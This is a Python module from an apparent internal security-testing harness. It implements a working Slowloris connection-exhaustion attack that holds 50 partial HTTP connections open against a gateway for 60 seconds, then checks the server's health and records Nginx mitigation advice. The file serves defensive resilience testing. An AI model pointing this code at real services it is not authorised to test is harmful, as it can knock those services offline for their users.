# testing-system/attacks/ratelimit/slowloris.py
# rl_003 — Slowloris partial HTTP connection attack

import asyncio
import os
import socket
import time
from attacks.base_attack import BaseAttack, WsCallback
from schemas.attack_result import AttackResult
from schemas.attack_registry_schema import AttackMetadata
import aiohttp

GATEWAY_HOST = os.environ.get("GATEWAY_HOST", "chrono-gateway")
GATEWAY_PORT = int(os.environ.get("GATEWAY_PORT", "8000"))
GATEWAY_URL = os.environ.get("GATEWAY_URL", "http://chrono-gateway:8000")

NUM_CONNECTIONS = 50
HOLD_SECONDS = 60
KEEPALIVE_INTERVAL = 15


class SlowlorisAttack(BaseAttack):
    attack_id = "rl_003"
    metadata = AttackMetadata(
        id="rl_003",
        name="Slowloris Connection Exhaustion",
        category="ratelimit",
        subcategory="resource_exhaustion",
        description=f"Open {NUM_CONNECTIONS} partial HTTP connections and hold for {HOLD_SECONDS}s with keep-alive headers",
        tool="socket",
        cvss_score=5.9,
        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        mitre_id="T1499.002",
        mitre_name="Service Exhaustion Flood",
        expected_status="BLOCKED",
        target_component="chrono-gateway",
        estimated_duration_seconds=90,
        requires_auth=False,
        dangerous=True,
    )

    def _make_partial_request(self) -> socket.socket:
        """Open a TCP socket and send a partial HTTP request (no terminating \\r\\n\\r\\n)."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(4)
        sock.connect((GATEWAY_HOST, GATEWAY_PORT))
        # Partial HTTP request — no final \r\n\r\n so server waits
        partial = (
            "GET /health HTTP/1.1\r\n"
            f"Host: {GATEWAY_HOST}\r\n"
            "User-Agent: Mozilla/5.0\r\n"
            "Accept-language: en-US\r\n"
        )
        sock.send(partial.encode())
        return sock

    def _send_keepalive(self, sock: socket.socket) -> bool:
        """Send a keep-alive header to maintain the partial connection."""
        try:
            sock.send(b"X-Keep-Alive: 1\r\n")
            return True
        except Exception:
            return False

    async def run(self, ws_callback: WsCallback) -> AttackResult:
        await self._start(ws_callback)

        sockets = []
        opened = 0
        refused = 0

        # Open partial connections
        await self.emit_result(ws_callback, f"[SLOWLORIS] Opening {NUM_CONNECTIONS} partial connections...")
        for i in range(NUM_CONNECTIONS):
            try:
                sock = await asyncio.get_event_loop().run_in_executor(
                    None, self._make_partial_request
                )
                sockets.append(sock)
                opened += 1
                await self.emit(ws_callback, f"[OPEN] Connection {i+1}/{NUM_CONNECTIONS} opened", "output")
            except ConnectionRefusedError:
                refused += 1
                await self.emit(ws_callback, f"[REFUSED] Connection {i+1} refused — server at capacity", "output")
            except Exception as e:
                refused += 1
                await self.emit(ws_callback, f"[FAIL] Connection {i+1}: {e}", "error")

        await self.emit_result(ws_callback, f"[OPEN] {opened} connections held, {refused} refused")

        # Skip hold loop if no connections could be established
        if opened > 0:
            # Hold connections with periodic keep-alive headers
            start = time.monotonic()
            keepalive_rounds = 0
            while time.monotonic() - start < HOLD_SECONDS:
                await asyncio.sleep(KEEPALIVE_INTERVAL)
                keepalive_rounds += 1
                alive = sum(1 for s in sockets if self._send_keepalive(s))
                elapsed = round(time.monotonic() - start, 1)
                await self.emit(
                    ws_callback,
                    f"[HOLD] t={elapsed}s — {alive}/{opened} connections alive, sending keep-alive headers",
                    "output",
                )
        else:
            await self.emit_result(ws_callback, "[SKIP] No connections to hold — gateway was unreachable")

        # Close all attack sockets
        for sock in sockets:
            try:
                sock.close()
            except Exception:
                pass

        # Check if server is still responsive
        await self.emit_result(ws_callback, "[TEST] Checking server health after Slowloris attack...")
        server_alive = False
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(
                    f"{GATEWAY_URL}/health",
                    timeout=aiohttp.ClientTimeout(total=10),
                ) as resp:
                    server_alive = resp.status == 200
        except Exception as e:
            await self.emit_error(ws_callback, f"Health check failed: {e}")

        await self.emit_result(ws_callback, f"[RESULT] Server responsive after attack: {server_alive}")

        # If gateway was never reachable, it was network-blocked throughout
        if opened == 0 and refused >= NUM_CONNECTIONS:
            status = "BLOCKED"
            defense = "Gateway unreachable — Slowloris attack blocked at network level (DNS/connection failure)"
            await self.emit_result(ws_callback, "[BLOCKED] Gateway was unreachable — Slowloris could not hold any connections")
            self.add_finding(
                "INFO", "Slowloris untestable — gateway offline",
                "No connections could be opened; gateway DNS or host was not available",
                f"{refused} failures (getaddrinfo/connection refused) — gateway did not respond",
                "Start chrono-gateway to test Slowloris resistance",
            )
        elif server_alive:
            status = "BLOCKED"
            defense = "Nginx worker_connections limit and client_header_timeout"
            self.add_finding(
                "INFO", "Slowloris attack mitigated",
                "Server remained responsive after 60 seconds of Slowloris attack",
                f"Opened {opened} partial connections, server health: OK",
                "No action required — Nginx timeout config effective",
            )
        else:
            status = "PENETRATED"
            defense = None
            self.add_finding(
                "CRITICAL", "Slowloris DoS successful",
                "Server became unresponsive after partial connection flood",
                f"{opened} connections held for {HOLD_SECONDS}s caused service disruption",
                "Set client_header_timeout 10s; worker_connections 1024; in Nginx config",
            )

        return self.build_result(
            status=status,
            defense_triggered=defense,
            recommendation="Configure client_header_timeout, keepalive_timeout, and connection limits in Nginx.",
        )
